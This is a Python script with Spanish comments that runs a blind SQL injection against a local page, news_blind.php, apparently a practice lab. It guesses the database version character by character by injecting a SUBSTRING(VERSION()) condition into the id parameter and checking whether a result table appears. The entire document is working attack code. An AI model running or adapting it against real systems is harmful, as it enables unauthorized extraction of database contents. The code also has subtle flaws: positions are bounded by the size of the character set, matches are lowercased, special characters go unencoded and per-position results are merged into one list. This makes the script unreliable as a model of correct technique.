# Lista para almacenar valores exitosos
import string

import requests
from bs4 import BeautifulSoup

exitosos_list = []

# Caracteres incluyendo letras, números y algunos especiales (excluyendo '+')
characters = string.ascii_letters + string.digits + "!@#$%^&*()_-=[]{}|;':,.<>?/`~"

# Construimos la URL con el valor actual de id y posición
url_template = "http://localhost/news_blind.php?id=1 AND SUBSTRING(VERSION(), {position}, 1)='{char}'"

# Iteramos sobre las posiciones
for position in range(1, len(characters) + 1):
    position_values = set()  # Conjunto para almacenar los valores únicos exitosos en esta posición
    for char in characters:
        # Convertimos a minúsculas tanto el carácter actual como el resultado de la versión
        url = url_template.format(position=position, char=char)
        try:
            # Realizamos la consulta a la URL
            response = requests.get(url)

            # Revisamos el código de respuesta
            if response.status_code == 200:
                # Analizamos el contenido HTML de la respuesta
                soup = BeautifulSoup(response.text, 'html.parser')

                # Buscamos la tabla en el HTML
                table = soup.find('table')

                # Verificamos si la tabla tiene al menos una fila
                if table and table.find('tr') and table.find('tr').find_next('tr'):
                    # Agregamos el carácter al conjunto de valores exitosos
                    position_values.add(char.lower())

            else:
                # Imprimimos un mensaje de error si la respuesta no es exitosa
                print(f"Posición {position}: ID {char} - Error: código de respuesta {response.status_code}")

        except Exception as e:
            # Manejamos cualquier excepción durante la ejecución
            print(f"Posición {position}: ID {char} - Error inesperado: {str(e)}")

    # Agregamos el conjunto de valores exitosos para esta posición a la lista principal
    if position_values:
        exitosos_list.extend(sorted(position_values))  # Extendemos la lista y la ordenamos

# Mostramos los valores exitosos al final
print("Valores exitosos:", exitosos_list)
